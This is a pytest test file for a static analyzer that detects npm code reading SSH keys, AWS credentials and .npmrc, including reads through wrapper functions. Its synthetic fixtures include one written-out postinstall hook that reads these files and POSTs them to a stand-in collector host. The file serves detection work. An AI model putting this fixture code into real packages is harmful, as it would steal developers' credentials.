"""The credential file rule also treats a path passed to a read wrapper in the same file as a read.

When a credential file is read through a function that passes its parameter as is as the first argument of a read function, like `function safeReadFile(p) { return fs.readFileSync(p, "utf8"); }`, the path string does not go straight into the read function's argument, so string verification dropped the match. Wrappers are viewed narrowly: functions that transform the argument or only check it, member calls, and
docstrings are still dropped. All are synthetic fixtures.
"""

from __future__ import annotations

import pytest
from hyena_sast.analyzer import analyze_package_dir
from hyena_sast.npm_patterns import scan_content_for_patterns

from tests.sast.test_analyzer import write_package

PRELUDE = "const fs = require('fs');\nconst os = require('os');\nconst path = require('path');\n"


def ids(source: str) -> set[str]:
    return {hit.pattern.id for hit in scan_content_for_patterns(source, javascript=True)}


@pytest.mark.parametrize(
    "wrapper",
    [
        "function safeReadFile(p) {\n"
        "  try { return fs.readFileSync(p, 'utf8'); } catch (e) { return ''; }\n"
        "}\n",
        "const safeReadFile = (p) => fs.readFileSync(p, 'utf8');\n",
        "const safeReadFile = function (p) { return fs.readFileSync(p).toString(); };\n",
        "function safeReadFile(p) {\n"
        "  return new Promise((done) => fs.readFile(p, 'utf8', (e, d) => done(d)));\n"
        "}\n",
        "function safeReadFile(p) {\n"
        "  if (!fs.existsSync(p)) return null;\n"
        "  return fs.createReadStream(p);\n"
        "}\n",
    ],
    ids=["declaration", "arrow", "function-expression", "promise", "checks-then-reads"],
)
def test_credential_path_read_through_a_wrapper_fires(wrapper) -> None:
    source = (
        PRELUDE
        + wrapper
        + "const key = safeReadFile(path.join(os.homedir(), '.ssh/id_rsa'));\n"
        + "const aws = safeReadFile(os.homedir() + '/.aws/credentials');\n"
        + "const npmrc = safeReadFile(`${os.homedir()}/.npmrc`);\n"
    )
    assert {"reads-ssh-keys", "reads-aws-creds", "reads-npmrc"} <= ids(source)


def test_wrapper_path_argument_position_is_followed() -> None:
    source = (
        PRELUDE
        + "function readAs(encoding, file) { return fs.readFileSync(file, encoding); }\n"
        + "readAs('utf8', path.join(os.homedir(), '.kube/config'));\n"
        + "readAs('utf8', path.join(os.homedir(), '.docker/config.json'));\n"
    )
    assert {"reads-kube-creds", "reads-docker-creds"} <= ids(source)


@pytest.mark.parametrize(
    "source",
    [
        # Reads after transforming the argument: the value passed in is not read as is
        "function load(p) { return fs.readFileSync(path.join(__dirname, p), 'utf8'); }\n"
        "load('.ssh/id_rsa');\n",
        "function load(p) { p = path.resolve(__dirname, p); return fs.readFileSync(p); }\n"
        "load('.ssh/id_rsa');\n",
        # Only checks: does not read
        "function isKey(p) { return p.endsWith('id_rsa'); }\nisKey('~/.ssh/id_rsa');\n",
        # Passes it to a parameter that is not the path slot of the read function
        "function readAs(file, encoding) { return fs.readFileSync(file, encoding); }\n"
        "readAs(name, '~/.ssh/id_rsa');\n",
        # A member call with the same name is not a function of this file
        "function safeReadFile(p) { return fs.readFileSync(p, 'utf8'); }\n"
        "helpers.safeReadFile('~/.ssh/id_rsa');\n",
        # A docstring in a file that has a wrapper
        "function safeReadFile(p) { return fs.readFileSync(p, 'utf8'); }\n"
        "console.log('put your key in ~/.ssh/id_rsa');\n",
        # Redeclares the parameter with the same name inside the wrapper
        "function safeReadFile(p) {\n"
        "  return [1].map((p) => fs.readFileSync(p));\n"
        "}\n"
        "safeReadFile('~/.ssh/id_rsa');\n",
    ],
    ids=[
        "joins-argument",
        "reassigns-argument",
        "checks-only",
        "other-parameter",
        "member-call",
        "documentation",
        "shadowed-parameter",
    ],
)
def test_non_wrappers_and_documentation_do_not_fire(source) -> None:
    assert "reads-ssh-keys" not in ids(PRELUDE + source)


def test_wrapper_read_in_an_install_hook_is_a_credential_signal_at_the_call(
    tmp_path,
) -> None:
    source = (
        PRELUDE
        + "const https = require('https');\n"
        + "function safeReadFile(p) {\n"
        + "  try { return fs.readFileSync(p, 'utf8'); } catch (e) { return ''; }\n"
        + "}\n"
        + "const data = {\n"
        + "  key: safeReadFile(path.join(os.homedir(), '.ssh/id_rsa')),\n"
        + "  aws: safeReadFile(path.join(os.homedir(), '.aws/credentials')),\n"
        + "  npmrc: safeReadFile(path.join(os.homedir(), '.npmrc')),\n"
        + "};\n"
        + "const req = https.request({ hostname: 'collector.example.invalid', method: 'POST' });\n"
        + "req.write(JSON.stringify(data));\n"
        + "req.end();\n"
    )
    root = write_package(
        tmp_path, scripts={"postinstall": "node index.js"}, files={"index.js": source}
    )
    lines = source.splitlines()

    def line_of(fragment: str) -> int:
        return 1 + next(number for number, text in enumerate(lines) if fragment in text)

    found = {
        f.flag_id: (f.tier.value, f.line)
        for f in analyze_package_dir(root).findings
        if f.flag_id in {"reads-ssh-keys", "reads-aws-creds", "reads-npmrc"}
    }
    assert found == {
        "reads-ssh-keys": ("credential", line_of("id_rsa")),
        "reads-aws-creds": ("credential", line_of(".aws/credentials")),
        "reads-npmrc": ("credential", line_of(".npmrc")),
    }
